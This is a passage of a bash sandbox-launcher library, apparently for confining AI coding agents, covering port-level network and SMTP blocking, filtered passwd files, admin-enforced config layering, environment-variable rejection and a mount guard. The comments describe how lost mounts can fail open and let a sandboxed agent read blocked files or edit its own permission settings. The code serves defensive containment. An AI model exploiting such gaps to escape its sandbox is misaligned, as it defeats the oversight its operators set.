            echo "sandbox: NOTE — network-filter entry '*' cannot be enforced at pasta's port-level layer (would block DNS); use NETWORK_FILTER_MODE=isolated for deny-all semantics. Skipping." >&2
        return 0
    fi

    # Wildcard hostname — needs SNI inspection (v1.2 L7 scope). NOTE
    # fires unconditionally (ASB-2026-002, vocal-by-default).
    if [[ "$_entry" == \** ]]; then
        echo "sandbox: NOTE — wildcard hostname entry '${_entry}' cannot be enforced at pasta's port-level layer (requires SNI inspection; v1.2 L7 proxy scope). Skipping." >&2
        return 0
    fi

    # Bare port → universal port exclusion.
    if [[ "$_entry" =~ ^([0-9]+)$ ]]; then
        _port="${BASH_REMATCH[1]}"
        _tcp["$_port"]=1
        _udp["$_port"]=1
        return 0
    fi

    # host:port or CIDR:port — extract the port; pasta's enforcement is
    # universal-port (we can't bind it to the host/CIDR portion). For
    # the v1.0 default blocklist this is the right answer: every
    # CIDR:port entry uses port 25 / 24 / 465 / 587 / 2525 (the SMTP
    # class) where universal closure is the desired threat model.
    if [[ "$_entry" =~ :([0-9]+)$ ]]; then
        _port="${BASH_REMATCH[1]}"
        # Note the host-specificity drop only when NETWORK_FILTER_VERBOSE=1
        # AND the host part is non-trivial (i.e., not a universal
        # loopback / any-address pattern). The "loopback + universal"
        # cases are structurally equivalent to a bare-port block here.
        local _suppress_note=false
        case "$_entry" in
            0.0.0.0/0:*|127.0.0.1:*|"[::]/0:"*|"[::1]:"*) _suppress_note=true ;;
        esac
        if [[ "${NETWORK_FILTER_VERBOSE:-0}" == "1" && "$_suppress_note" != "true" ]]; then
            echo "sandbox: NOTE — entry '${_entry}' enforced as universal port-${_port} block (pasta does not filter by host/CIDR at this layer); use the v1.2 L7 proxy for host-specific port carve-outs." >&2
        fi
        _tcp["$_port"]=1
        _udp["$_port"]=1
        return 0
    fi

    # Bare hostname, CIDR-without-port, or unrecognized form — no
    # enforcement at this layer. NOTE fires unconditionally
    # (ASB-2026-002, vocal-by-default): operators writing
    # `NETWORK_BLOCKLIST+=("evil.com")` should not silently
    # discover their configured restriction is a no-op.
    echo "sandbox: NOTE — hostname/CIDR entry '${_entry}' cannot be enforced at pasta's port-level layer (no port to exclude); use the v1.2 L7 proxy for SNI-aware filtering or isolated mode for hard deny-all. Skipping." >&2
}

# ── Passwd filtering (LDAP/AD user enumeration prevention) ────────
#
# Generates a minimal /etc/passwd and /etc/nsswitch.conf for use inside
# the sandbox.  The filtered passwd contains only system accounts
# (UID < 1000) and the current user.  The filtered nsswitch.conf
# replaces "ldap", "sss", and "compat" with "files" for the passwd
# and group databases, so getent only returns local entries.
#
# Sets _FILTERED_PASSWD, _FILTERED_GROUP and _FILTERED_NSSWITCH to the
# generated paths.  Backends that support file overlays (bwrap) use these
# directly.
#
# Concurrency (#79): every call builds into its OWN fresh directory
# ($_USER_DATA_DIR/.passwd-filter/l.XXXXXX), never a shared fixed path.
# A bind mount follows the inode, so rewriting a shared file in place
# would mutate /etc/passwd inside already-running sandboxes, and
# concurrent launches would interleave partial writes.  Per-launch dirs
# make instances fully independent.  The result is validated before use
# (7 fields per passwd line, current uid present); on any failure the
# function returns 1 and the caller must abort, since FILTER_PASSWD is a
# hardening setting and binding a broken passwd is never correct.
#
# Cleanup: an unlinked file stays valid for a mount that already holds
# its inode, so pruning can never break a running sandbox.  Each launch
# prunes per-launch dirs (and legacy shared files) older than a day; a
# launch binds within milliseconds of generating, so that window is safe.

# Test hooks: _PASSWD_SRC_FILE / _GROUP_SRC_FILE redirect the base
# passwd/group source (test.sh #79 cases set them AFTER sourcing this
# file with _SANDBOX_LIB_NO_INIT=1). They must never come from the
# environment: an inherited value (e.g. via a Slurm --export on the
# compute-node re-entry, or the launch env) would let the caller choose
# the /etc/passwd and /etc/group the sandbox sees. Drop any inherited
# copy at source time; only in-process assignment after sourcing works.
unset _PASSWD_SRC_FILE _GROUP_SRC_FILE

# Echo the start time (clock ticks since boot, /proc/PID/stat field 22)
# of PID, or nothing if it is not running. Pid + start time identifies a
# process across PID reuse.
_proc_starttime() {
    local _stat
    _stat="$(cat "/proc/$1/stat" 2>/dev/null)" || return 1
    _stat="${_stat##*) }"
    # shellcheck disable=SC2086  # intentional word split of stat fields
    set -- $_stat
    printf '%s' "${20:-}"
}

# Per-launch passwd dirs are the bind SOURCES of /etc/passwd, /etc/group
# and /etc/nsswitch.conf in a running sandbox. Removing a source never
# detaches the mount (it pins the inode) on a local filesystem, but the
# base dir lives under ~/.config, which is NFS on most HPC systems: a
# launch on ANOTHER host deleting it makes the running sandbox's reads of
# /etc/passwd fail with ESTALE (getpwuid() fails; ssh/git break). The
# old rule (anything older than 24 h) hit exactly the long-running
# sessions this is used for. Each dir is therefore tagged with its
# launcher ("<host> <pidns> <pid> <starttime>"; the pid survives the exec
# into the backend) and removed only when that launcher is gone on this
# host. Dirs from other hosts (liveness unknowable) and untagged
# pre-upgrade dirs are removed only after 30 days.
_passwd_owner_tag() {
    local _st _ns
    _st="$(_proc_starttime "$1")" || return 1
    [[ -n "$_st" ]] || return 1
    _ns="$(stat -L -c %i "/proc/$1/ns/pid" 2>/dev/null)" || _ns="?"
    printf '%s %s %s %s\n' "${HOSTNAME:-$(hostname 2>/dev/null)}" "$_ns" "$1" "$_st"
}

_prune_passwd_launch_dirs() {
    local _base="$1" _d _n _h _ns _pid _st _me _me_host _me_ns
    _me="$(_passwd_owner_tag $$)" || _me=""
    read -r _me_host _me_ns _ <<< "$_me"

    # Age sweep of other hosts' and untagged dirs (#104). On NFS those pile
    # up (one per node a job landed on), so the sweep must not cost a fork
    # per dir: one `find` lists every dir past 30 days, the loop below only
    # looks names up. It is also rate-limited to once an hour (the stamp
    # holds an epoch; a shared NFS stamp lets other hosts skip it too): a
    # 30-day rule loses nothing by running hourly. The liveness pruning of
    # this host's dirs is not rate-limited.
    local -A _old=()
    local _now _last="" _stamp="$_base/.pruned"
    printf -v _now '%(%s)T' -1
    [[ -f "$_stamp" && ! -L "$_stamp" ]] && read -r _last < "$_stamp" 2>/dev/null
    if [[ ! "$_last" =~ ^[0-9]+$ ]] || (( _now - _last >= 3600 || _now < _last )); then
        while IFS= read -r -d '' _d; do
            _old["${_d##*/}"]=1
        done < <(find "$_base" -mindepth 1 -maxdepth 1 -name 'l.*' \
                      -mmin +43200 -print0 2>/dev/null)
        printf '%s\n' "$_now" > "$_stamp" 2>/dev/null || true
    fi

    for _d in "$_base"/l.*; do
        [[ -d "$_d" && ! -L "$_d" && -O "$_d" ]] || continue
        _n="${_d##*/}"
        _h=""
        if [[ -f "$_d/.owner" && ! -L "$_d/.owner" ]]; then
            read -r _h _ns _pid _st < "$_d/.owner" 2>/dev/null || true
        fi
        if [[ -n "$_h" && -n "$_me_host" && "$_h" == "$_me_host" \
              && "$_ns" == "$_me_ns" && "$_pid" =~ ^[0-9]+$ ]]; then
            # Ours on this host: remove once the launcher is gone.
            [[ "$(_passwd_owner_tag "$_pid" 2>/dev/null)" == "$_h $_ns $_pid $_st" ]] && continue
            rm -rf -- "$_d" 2>/dev/null || true
        elif [[ -n "${_old[$_n]:-}" ]]; then
            rm -rf -- "$_d" 2>/dev/null || true
        fi
    done
}

generate_filtered_passwd() {
    _is_true "${FILTER_PASSWD:-true}" || return 0

    local base="$_USER_DATA_DIR/.passwd-filter"
    mkdir -p "$base" || { echo "sandbox: cannot create $base" >&2; return 1; }

    # Best-effort prune of stale per-launch dirs and pre-#79 shared files.
    _prune_passwd_launch_dirs "$base"
    find "$base" -mindepth 1 -maxdepth 1 -type f ! -name .pruned \
        -mmin +1440 -delete 2>/dev/null || true

    local tmpdir
    tmpdir="$(mktemp -d "$base/l.XXXXXX")" || {
        echo "sandbox: cannot create per-launch dir under $base" >&2
        return 1
    }
    chmod 755 "$tmpdir" 2>/dev/null || true
    _passwd_owner_tag $$ > "$tmpdir/.owner" 2>/dev/null || true

    local my_uid my_name
    my_uid="$(id -u)"
    my_name="$(id -un)"

    # Minimal passwd: system accounts (UID < 1000) from the local file.
    # Does NOT use getent for the base set (that would pull all LDAP users).
    # Strict: only well-formed records with a numeric uid.  A bare
    # `$3 < 1000` also passes blank lines, `#` comments and NIS `+`/`-`
    # lines (empty/non-numeric $3 compares as a string), which the
    # validation below would then reject.  Source path is overridable
    # for tests only.
    awk -F: 'NF == 7 && $3 ~ /^[0-9]+$/ && $3 < 1000' "${_PASSWD_SRC_FILE:-/etc/passwd}" > "$tmpdir/passwd"

    # Append specific users via getent (handles both local and LDAP).
    # Current user + service users needed by tools inside the sandbox.
    for _svc_user in "$my_name" slurm munge nobody; do
        if ! grep -q "^${_svc_user}:" "$tmpdir/passwd"; then
            getent passwd "$_svc_user" >> "$tmpdir/passwd" 2>/dev/null || true
        fi
    done
    # Fallback: resolve the current user by uid if the name lookup missed.
    if ! awk -F: -v u="$my_uid" '$3 == u { f = 1 } END { exit !f }' "$tmpdir/passwd"; then
        getent passwd "$my_uid" >> "$tmpdir/passwd" 2>/dev/null || true
    fi

    # Validate before anything binds it: exactly 7 fields on every line,
    # and the current uid must be present (getpwuid() must not fail).
    if ! awk -F: 'NF != 7 { exit 1 }' "$tmpdir/passwd" \
       || ! awk -F: -v u="$my_uid" '$3 == u { f = 1 } END { exit !f }' "$tmpdir/passwd"; then
        echo "sandbox: generated filtered passwd is invalid (malformed line or uid $my_uid missing); refusing to launch with FILTER_PASSWD=true" >&2
        rm -rf "$tmpdir"
        return 1
    fi

    # Minimal group: system groups (GID < 1000) from the local file.
    awk -F: 'NF == 4 && $3 ~ /^[0-9]+$/ && $3 < 1000' "${_GROUP_SRC_FILE:-/etc/group}" > "$tmpdir/group"

    # Append current user's groups, service groups, and well-known groups
    # by name (nogroup/nfsnobody may appear via NFS even when not in id -G).
    for _svc_group in nogroup nfsnobody; do
        if ! grep -q "^${_svc_group}:" "$tmpdir/group"; then
            getent group "$_svc_group" >> "$tmpdir/group" 2>/dev/null || true
        fi
    done
    # Add all of the current user's groups (by GID and by name as fallback).
    # This ensures `id` inside the sandbox shows the correct group names,
    # even though supplementary groups are always preserved at the kernel level
    # (bwrap does not use --unshare-user, so file permissions work regardless).
    for _svc_gid in $(id -G) $(getent passwd slurm 2>/dev/null | cut -d: -f4) $(getent passwd munge 2>/dev/null | cut -d: -f4); do
        if ! grep -q "^[^:]*:[^:]*:${_svc_gid}:" "$tmpdir/group"; then
            getent group "$_svc_gid" >> "$tmpdir/group" 2>/dev/null || true
        fi
    done
    # Fallback: also try by name (some LDAP setups resolve names but not GIDs)
    for _svc_gname in $(id -Gn 2>/dev/null); do
        if ! grep -q "^${_svc_gname}:" "$tmpdir/group"; then
            getent group "$_svc_gname" >> "$tmpdir/group" 2>/dev/null || true
        fi
    done

    # nsswitch.conf: replace ldap/sss/compat with files-only for passwd/group
    if [[ -f /etc/nsswitch.conf ]]; then
        sed -E \
            -e 's/^(passwd|group):.*$/\1:         files/' \
            /etc/nsswitch.conf > "$tmpdir/nsswitch.conf"
    else
        printf 'passwd:         files\ngroup:          files\nhosts:          files dns\n' \
            > "$tmpdir/nsswitch.conf"
    fi

    # Group must be well-formed too (4 fields); a partial group file
    # breaks id/getgrgid just like a partial passwd.
    if ! awk -F: 'NF != 4 { exit 1 }' "$tmpdir/group"; then
        echo "sandbox: generated filtered group is invalid (malformed line); refusing to launch with FILTER_PASSWD=true" >&2
        rm -rf "$tmpdir"
        return 1
    fi

    _FILTERED_PASSWD="$tmpdir/passwd"
    _FILTERED_GROUP="$tmpdir/group"
    _FILTERED_NSSWITCH="$tmpdir/nsswitch.conf"
}

# ── Config layers (Phases 1–3) ───────────────────────────────────
#
# Defined as a function so test-admin-narrowing.sh can drive the real
# production path against a scratch admin config (via
# _select_config_files); production calls it once, below.
_load_config_layers() {
    # ── Phase 1: Source admin config (trusted — admin-owned, root-protected) ──
    #
    # Missing-vs-malformed boundary: a missing admin config file causes
    # _ADMIN_CONF to be unset above, so this block is skipped entirely and
    # the sandbox runs in user-only mode. A present-but-malformed admin
    # config is caught here: parse errors abort via _source_trusted_config,
    # and shape errors on ALLOWED_PROJECT_PARENTS abort via
    # _validate_admin_allowed_project_parents. There is no fall-through to
    # a permissive default once admin has spoken.
    if [[ -n "$_ADMIN_CONF" && -f "$_ADMIN_CONF" ]]; then
        # Unset before sourcing so we can detect whether admin explicitly
        # sets ALLOWED_PROJECT_PARENTS. Lib defaults at line 68 mean the
        # variable is always set before this point; unsetting lets the
        # post-source declare -p check distinguish "admin silent" (apply
        # narrowing default "/") from "admin set" (snapshot admin's value).
        unset ALLOWED_PROJECT_PARENTS
        # Same for MOUNT_GUARD: only an explicit admin value is enforced.
        unset MOUNT_GUARD
        # Same for ALLOW_NESTED_SANDBOX: only an explicit admin value pins it.
        unset ALLOW_NESTED_SANDBOX
        _source_trusted_config "$_ADMIN_CONF"
        if declare -p ALLOW_NESTED_SANDBOX &>/dev/null; then
            _ADMIN_ALLOW_NESTED_SANDBOX="$ALLOW_NESTED_SANDBOX"
        else
            _ADMIN_ALLOW_NESTED_SANDBOX=""
            ALLOW_NESTED_SANDBOX=false
        fi
        if declare -p MOUNT_GUARD &>/dev/null; then
            _ADMIN_MOUNT_GUARD="$MOUNT_GUARD"
        else
            _ADMIN_MOUNT_GUARD=""
            MOUNT_GUARD="repair"
        fi
        if declare -p ALLOWED_PROJECT_PARENTS &>/dev/null; then
            _admin_set_app=true
            _validate_admin_allowed_project_parents
        else
            _admin_set_app=false
            # Restore lib default so downstream code paths see a populated
            # array. The narrowing merge uses _ADMIN_ALLOWED_PROJECT_PARENTS
            # (set to ("/") by _snapshot_admin_config when admin is silent),
            # not this value, so no permissive admin policy results.
            ALLOWED_PROJECT_PARENTS=("/fh/fast" "/fh/scratch" "$HOME")
        fi
        _snapshot_admin_config
    fi

    # ── Phase 2: Load user config (untrusted — runs in isolated subprocess) ──
    _load_untrusted_config "$_USER_CONF" "User config"

    # ── Phase 3: Enforce admin policy ──
    # Pure comparison + merge — no re-sourcing, no eval of untrusted code.
    if [[ -n "$_ADMIN_CONF" ]]; then
        _enforce_admin_policy "User config"
    fi
}

# ── Launch overrides: env / CLI beat every config layer ──────────
#
# Explicit launch-time selections (`--backend`, SANDBOX_BACKEND, and
# the PRIVATE_TMP / PRIVATE_IPC / FILTER_PASSWD / NETWORK_FILTER_MODE /
# NETWORK_FILTER_FALLBACK / NETWORK_MAIL_BLOCK env vars, captured at
# the top of this file before the defaults were assigned) win over
# user config AND conf.d — but never over an admin pin, which is
# re-checked afterwards.
#
# Called from load_project_config() AFTER conf.d, so a per-project
# file can no longer override an explicit `--backend` or env value
# (it used to: this ran at source time, before conf.d was loaded).
# Idempotent: the saved override values are not consumed.
_apply_launch_overrides() {
    if [[ -n "${_SANDBOX_BACKEND_OVERRIDE:-}" ]]; then
        SANDBOX_BACKEND="$_SANDBOX_BACKEND_OVERRIDE"
    fi
    [[ -n "${_PRIVATE_TMP_OVERRIDE:-}" ]]    && PRIVATE_TMP="$_PRIVATE_TMP_OVERRIDE"
    [[ -n "${_PRIVATE_IPC_OVERRIDE:-}" ]]    && PRIVATE_IPC="$_PRIVATE_IPC_OVERRIDE"
    [[ -n "${_FILTER_PASSWD_OVERRIDE:-}" ]]  && FILTER_PASSWD="$_FILTER_PASSWD_OVERRIDE"
    [[ -n "${_NETWORK_FILTER_MODE_OVERRIDE:-}" ]]     && NETWORK_FILTER_MODE="$_NETWORK_FILTER_MODE_OVERRIDE"
    [[ -n "${_NETWORK_FILTER_FALLBACK_OVERRIDE:-}" ]] && NETWORK_FILTER_FALLBACK="$_NETWORK_FILTER_FALLBACK_OVERRIDE"
    [[ -n "${_NETWORK_MAIL_BLOCK_OVERRIDE:-}" ]]      && NETWORK_MAIL_BLOCK="$_NETWORK_MAIL_BLOCK_OVERRIDE"
    [[ -n "${_MOUNT_GUARD_OVERRIDE:-}" ]]             && MOUNT_GUARD="$_MOUNT_GUARD_OVERRIDE"
    [[ -n "${_MOUNT_GUARD_INTERVAL_OVERRIDE:-}" ]]    && MOUNT_GUARD_INTERVAL="$_MOUNT_GUARD_INTERVAL_OVERRIDE"
    [[ -n "${_MOUNT_GUARD_REBIND_OVERRIDE:-}" ]]      && MOUNT_GUARD_REBIND="$_MOUNT_GUARD_REBIND_OVERRIDE"
    # env can loosen user config but cannot weaken admin-set values.
    if [[ -n "${_ADMIN_CONF:-}" ]]; then
        _enforce_admin_scalars "Launch override (env/CLI)"
    fi
    return 0
}

# ── SANDBOX_ENV: validate and split into host PATH + child env ──
#
# SANDBOX_ENV used to be `export`ed into the launcher shell after admin
# enforcement, so an entry named like a config variable
# (NETWORK_FILTER_MODE=open, PRIVATE_TMP=false, HOME_ACCESS=write, …)
# silently replaced the resolved — admin-enforced — value, and entries
# like TMPDIR or LD_PRELOAD changed how the launcher itself behaved.
#
# Now:
#   * PATH  — still exported host-side (documented layering: the
#             backend prepends chaperon/sandbox stubs on top). The
#             launcher's PATH is the user's own anyway.
#   * every other entry is applied ONLY to the sandboxed command (via
#     `env NAME=VALUE… CMD` at exec time, see sandbox-exec.sh), and is
#     rejected with a warning when the name
#       - is not a valid identifier,
#       - is a config variable (_CONFIG_ARRAYS / _CONFIG_SCALARS),
#       - is launcher-internal (leading `_`) or a sandbox/launcher
#         setting family (SANDBOX_*, CHAPERON_*, LANDLOCK_*, NETWORK_*,
#         CLEANUP_MATERIALIZED_BLOCKED_FILES),
#       - is hidden (HIDE_FROM_SANDBOX, incl. the built-in floor), or
#       - is blocked (BLOCKED_ENV_VARS / BLOCKED_ENV_PATTERNS, unless in
#         ALLOWED_ENV_VARS) — injecting a value for a blocked name would
#         otherwise bypass the scrub that previously removed it.
#
# Sets: _SANDBOX_ENV_PATH (empty = no PATH entry), _SANDBOX_CHILD_ENV.
_sandbox_env_reject_reason() {
    local _n="$1" _c
    if [[ ! "$_n" =~ ^[A-Za-z_][A-Za-z0-9_]*$ ]]; then
        echo "not a valid variable name"; return 0
    fi
    for _c in "${_CONFIG_ARRAYS[@]}" "${_CONFIG_SCALARS[@]}"; do
        if [[ "$_n" == "$_c" ]]; then
            echo "is a sandbox config variable — set it as a config value, not via SANDBOX_ENV"; return 0
        fi
    done
    case "$_n" in
        _*)
            echo "names starting with '_' are reserved for the launcher"; return 0 ;;
        SANDBOX_*|CHAPERON_*|LANDLOCK_*|NETWORK_*|CLEANUP_MATERIALIZED_BLOCKED_FILES)
            echo "is a sandbox/launcher setting"; return 0 ;;
    esac
    while IFS= read -r _c; do
        if [[ "$_n" == "$_c" ]]; then
            echo "is listed in HIDE_FROM_SANDBOX"; return 0
        fi
    done < <(_hide_from_sandbox_names 2>/dev/null)
    if ! _is_allowed_env "$_n"; then
        for _c in "${BLOCKED_ENV_VARS[@]+"${BLOCKED_ENV_VARS[@]}"}"; do
            if [[ "$_n" == "$_c" ]]; then
                echo "is in BLOCKED_ENV_VARS (add it to ALLOWED_ENV_VARS to pass it)"; return 0
            fi
        done
        if _is_blocked_by_pattern "$_n"; then
            echo "matches BLOCKED_ENV_PATTERNS (add it to ALLOWED_ENV_VARS to pass it)"; return 0
        fi
    fi
    return 1
}

_prepare_sandbox_env() {
    _SANDBOX_ENV_PATH=""
    _SANDBOX_CHILD_ENV=()
    local _entry _name _reason
    for _entry in "${SANDBOX_ENV[@]+"${SANDBOX_ENV[@]}"}"; do
        if [[ "$_entry" != *=* ]]; then
            echo "WARNING: SANDBOX_ENV entry '${_entry}' is not NAME=VALUE — ignored." >&2
            continue
        fi
        _name="${_entry%%=*}"
        if [[ "$_name" == "PATH" ]]; then
            _SANDBOX_ENV_PATH="${_entry#*=}"
            continue
        fi
        if _reason="$(_sandbox_env_reject_reason "$_name")"; then
            echo "WARNING: SANDBOX_ENV entry '${_name}' ignored: ${_reason}." >&2
            continue
        fi
        _SANDBOX_CHILD_ENV+=("$_entry")
    done
    return 0
}

# ── Mount guard ─────────────────────────────────────────────────
#
# Why: a bind mount can disappear from a RUNNING sandbox without anything
# inside it doing so.
#   * rename()/unlink()/rmdir() of a path that is a mount point in
#     another mount namespace succeeds and detaches the mount in every
#     namespace (Linux >= 3.18). The launcher's own overlays no longer do
#     this (agents/overlay-fs.py writes in place), but anything else on
#     the host can: an editor or `claude` outside saving
#     ~/.claude/settings.json via rename, a package upgrade replacing a
#     masked binary, config management rewriting /etc/nsswitch.conf.
#   * On NFS, a rename/unlink by ANOTHER client, or a directory the
#     client decides is stale (ESTALE on revalidation), makes
#     d_invalidate() detach every mount at or below that dentry, in every
#     namespace (settylab/dotto-nexus#386: the project bind and its
#     .sandbox-state child vanished mid-session).
# The path then falls through to whatever is mounted underneath. For the
# project bind that is usually a read-only parent (fails closed), but a
# lost read-only overlay or /dev/null / tmpfs mask FAILS OPEN: the agent
# can read a blocked file, or write a file it must not (its own
# permission settings, host-executed agent config, .sandbox-state).
#
# How: after backend_prepare the backend lists the mounts it asked for
# (backend_mount_expectations: "<kind> <path>", kind = rw | ro | mask).
# A host-side watcher (started just before backend_exec, so it outlives
# the exec as a child of the backend process) finds the sandbox's mount
# namespace among the launcher's descendants, records which expected
# mount points are present (the baseline; anything absent there is
# never reported, so path-spelling differences cannot cause false
# alarms), and re-reads /proc/<pid>/mountinfo every MOUNT_GUARD_INTERVAL
# seconds. A lost mount is classified by what the path falls through to
# (the deepest remaining mount above it):
#   EXPOSED  — a mask, or a read-only overlay whose fall-through mount is
#              writable, on a POLICY path (under $HOME, the project dir,
#              an EXTRA_WRITABLE_PATHS entry or the install dir, or a
#              BLOCKED_FILES / EXTRA_BLOCKED_PATHS entry), falling through
#              to a host filesystem (not tmpfs); or a read-only mount that
#              turned read-write. MOUNT_GUARD=kill terminates the sandbox.
#   degraded — everything else (lost writable bind, loss that falls
#              through to something read-only or to a tmpfs, loss of a
#              system mask such as /usr/bin/sbatch). Reported only.
# MOUNT_GUARD=repair (bwrap): a lost read-only overlay or mask is put
# back by backends/mount-repair.py, which enters the sandbox's user and
# mount namespaces (owned by the invoking user, so no privilege is
# needed) and re-creates the same kind of mount: /dev/null or an empty
# tmpfs for a mask, a read-only bind of the object now at the path for a
# path bound onto itself. The backend marks which expectations can be
# repaired ("<kind>:<how>"); masks qualify only as leaves (no other
# expected mount below). With MOUNT_GUARD_REBIND a bind of a path onto
# itself (rw:same, ro:same) is also repaired when it is not a leaf: the
# kernel drops the nested binds together with it, so the repair walks
# the lost ones parents before children (by path depth), refuses a
# parent while an expected mount below it is still present (it would be
# hidden) and a child while an expected mount above it is missing, and
# re-reads the mount table after each step. A rw bind comes back with
# the options it had at arming (nosuid, nodev, ...). A refused repair (symlink at the path, host object changed
# type or owner, no kernel support) is reported like warn and retried
# with exponential backoff (the interval, doubling, capped at 60 s), so a
# path that reappears is protected again. So is a repair that ran but
# left nothing in place (the path is not a mount point afterwards, or
# its topmost mount is still the one seen before: the fresh mount was
# detached again): there is nothing a retry could stack onto, and the
# helper does not mount over a mount that is already right, so even a
# mount that only became visible late is never doubled. It is reported
# once, retried without a count limit (like a refusal, at most one
# helper run per 60 s once the backoff is capped) and announced as
# RESTORED when a later attempt shows. A repair that put a NEW mount at
# the path in the wrong read-only state is not retried.
# Reports go to the launching terminal (the backend process's stderr,
# /dev/tty as fallback) with a bell, to syslog (logger) and to tmux
# (display-message) when available. Each loss is reported once.

_mount_guard_strictness_idx() {
    case "$1" in
        off)    echo 0 ;;
        warn)   echo 1 ;;
        repair) echo 2 ;;
        *)      echo 3 ;;
    esac
}

# mountinfo escapes space, tab, newline and backslash as octal.
_mg_esc() {
    local _s="$1"
    _s="${_s//\\/\\134}"
    _s="${_s// /\\040}"
    _s="${_s//$'\t'/\\011}"
    _s="${_s//$'\n'/\\012}"
    printf '%s' "$_s"
}

declare -A _MG_TOP_OPTS=() _MG_TOP_FS=() _MG_TOP_ID=() _MG_ID_PAR=()
# _mg_read_mountinfo PID — index PID's mountinfo by mount point; for a
# stacked mount point the last listed (topmost) entry wins. _MG_ID_PAR
# maps every mount id to its parent's id (the mount tree, for _mg_hidden).
#
# No here-strings and no $(cat): this runs every MOUNT_GUARD_INTERVAL for
# the whole session, and bash < 5.1 backs each `<<<` with a temp file in
# $TMPDIR (one per mountinfo line, created and unlinked on every pass).
# Fields are single-space separated (spaces in paths are escaped \040).
_mg_read_mountinfo() {
    local _line _rest _mp _opts _fs _id _src="/proc/$1/mountinfo"
    local -a _lines=()
    [[ "$1" == /* ]] && _src="$1"   # a mountinfo file (unit tests)
    _MG_TOP_OPTS=(); _MG_TOP_FS=(); _MG_TOP_ID=(); _MG_ID_PAR=()
    { mapfile -t _lines < "$_src"; } 2>/dev/null || return 1
    (( ${#_lines[@]} )) || return 1
    for _line in "${_lines[@]}"; do
        [[ -n "$_line" ]] || continue
        # id parent major:minor root MOUNTPOINT OPTIONS ...
        _id="${_line%% *}"
        _rest="${_line#* }"; _MG_ID_PAR[$_id]="${_rest%% *}"
        _rest="${_line#* * * * }"
        _mp="${_rest%% *}"
        _rest="${_rest#* }"; _opts="${_rest%% *}"
        _fs="${_line#* - }"; _fs="${_fs%% *}"
        _MG_TOP_ID[$_mp]="$_id"
        _MG_TOP_OPTS[$_mp]="$_opts"
        _MG_TOP_FS[$_mp]="$_fs"
    done
}

# _mg_covering ESCAPED_PATH — deepest present mount point strictly above.
_mg_covering() {
    local _p="$1"
    while [[ "$_p" != "/" ]]; do
        _p="${_p%/*}"; [[ -n "$_p" ]] || _p="/"
        if [[ -n "${_MG_TOP_FS[$_p]+x}" ]]; then printf '%s' "$_p"; return 0; fi
    done
    return 1
}

# _mg_hidden INDEX — true when the topmost mount at expectation INDEX's
# path is in the table but cannot be reached: a mount that was made later
# sits on an ancestor path and is not one of its own ancestors, so path
# resolution goes through that newer mount and never meets it. This is
# what happens to a read-only overlay that was mounted onto the
# fall-through path while its parent bind was missing, once the parent
# is bound again. Sets _MG_HIDER to the covering mount point. A mount
# that is merely stacked under another one at the same path is not
# hidden by this rule (only mounts on strict ancestors count).
_MG_HIDER=""
_mg_hidden() {
    local _mp="${_MG_ESC[$1]}" _id _par _n=0 _r="" _c
    local -A _chain=()
    _MG_HIDER=""
    _id="${_MG_TOP_ID[$_mp]:-}"
    [[ -n "$_id" ]] || return 1
    _par="${_MG_ID_PAR[$_id]:-}"
    while [[ -n "$_par" && -z "${_chain[$_par]+x}" ]] && (( _n++ < 4096 )); do
        _chain[$_par]=1; _par="${_MG_ID_PAR[$_par]:-}"
    done
    # every mount point on the way down to the path must be on the chain
    # (the root's own entry has no mount point above it)
    [[ "$_mp" != / && -n "${_MG_TOP_FS[/]+x}" && -z "${_chain[${_MG_TOP_ID[/]}]+x}" ]] && { _MG_HIDER=/; return 0; }
    local _rest="${_mp#/}" _part
    while [[ "$_rest" == */* ]]; do
        _part="${_rest%%/*}"; _rest="${_rest#*/}"; _r="$_r/$_part"
        if [[ -n "${_MG_TOP_FS[$_r]+x}" && -z "${_chain[${_MG_TOP_ID[$_r]}]+x}" ]]; then
            _MG_HIDER="$_r"; return 0
        fi
    done
    return 1
}

_mg_is_ro() { [[ ",$1," == *,ro,* ]]; }

# Filesystems whose content is not host data (a fall-through onto one of
# these shows an empty/synthetic dir, not the protected host path).
_mg_is_synthetic_fs() {
    case "$1" in
        tmpfs|ramfs|proc|sysfs|devpts|devtmpfs|mqueue|cgroup|cgroup2|"") return 0 ;;
    esac
    return 1
}

# _mg_children PID — direct children (all threads), no procps needed.
_mg_children() {
    local _c
    if compgen -G "/proc/$1/task/*/children" >/dev/null; then
        for _c in $(cat /proc/"$1"/task/*/children 2>/dev/null); do printf '%s\n' "$_c"; done
    else
        pgrep -P "$1" 2>/dev/null || true
    fi
}

# _mount_guard_prepare PROJECT_DIR — fill the expectation arrays from the
# backend's mount list. Returns 1 when there is nothing to guard.
# _MG_HOW[i]: how MOUNT_GUARD=repair may re-create the mount (null |
# tmpfs | ro; empty = not repairable); for ro, _MG_FTYPE/_MG_UID hold
# the host object's type (f|d) and owner now, before the sandbox starts.
_MG_KIND=(); _MG_PATH=(); _MG_ESC=(); _MG_POLICY=(); _MG_HOW=(); _MG_FTYPE=(); _MG_UID=()
_mount_guard_prepare() {
    local _proj="$1" _kind _path _e _r _how
    _MG_KIND=(); _MG_PATH=(); _MG_ESC=(); _MG_POLICY=(); _MG_HOW=(); _MG_FTYPE=(); _MG_UID=()
    declare -F backend_mount_expectations >/dev/null || return 1
    local -a _roots=("$HOME" "$_proj" "${SANDBOX_DIR:-}")
    local -A _exact=()
    while IFS= read -r _e; do [[ -n "$_e" ]] && _roots+=("$_e"); done \
        < <(_effective_extra_writable_paths 2>/dev/null)
    for _e in "${BLOCKED_FILES[@]+"${BLOCKED_FILES[@]}"}" \
              "${EXTRA_BLOCKED_PATHS[@]+"${EXTRA_BLOCKED_PATHS[@]}"}"; do
        [[ -n "$_e" ]] || continue
        _exact[$_e]=1
        _r="$(readlink -f -- "$_e" 2>/dev/null)" && [[ -n "$_r" ]] && _exact[$_r]=1
    done
    local -A _seen=()
    while read -r _kind _path; do
        [[ -n "$_path" && "$_path" == /* ]] || continue
        _how="${_kind#*:}"; [[ "$_how" == "$_kind" ]] && _how=""
        _kind="${_kind%%:*}"
        case "$_kind" in rw|ro|mask) ;; *) continue ;; esac
        case "$_kind:$_how" in mask:null|mask:tmpfs|ro:same) ;; rw:same) [[ "${MOUNT_GUARD_REBIND:-true}" == true ]] || _how="" ;; *) _how="" ;; esac
        _path="${_path%/}"; [[ -n "$_path" ]] || _path="/"
        [[ "$_path" == "/" ]] && continue
        local _policy=0
        if [[ -n "${_exact[$_path]:-}" ]]; then
            _policy=1
        else
            for _r in "${_roots[@]}"; do
                [[ -n "$_r" ]] || continue
                if [[ "$_path" == "$_r" || "$_path" == "${_r%/}/"* ]]; then _policy=1; break; fi
            done
        fi
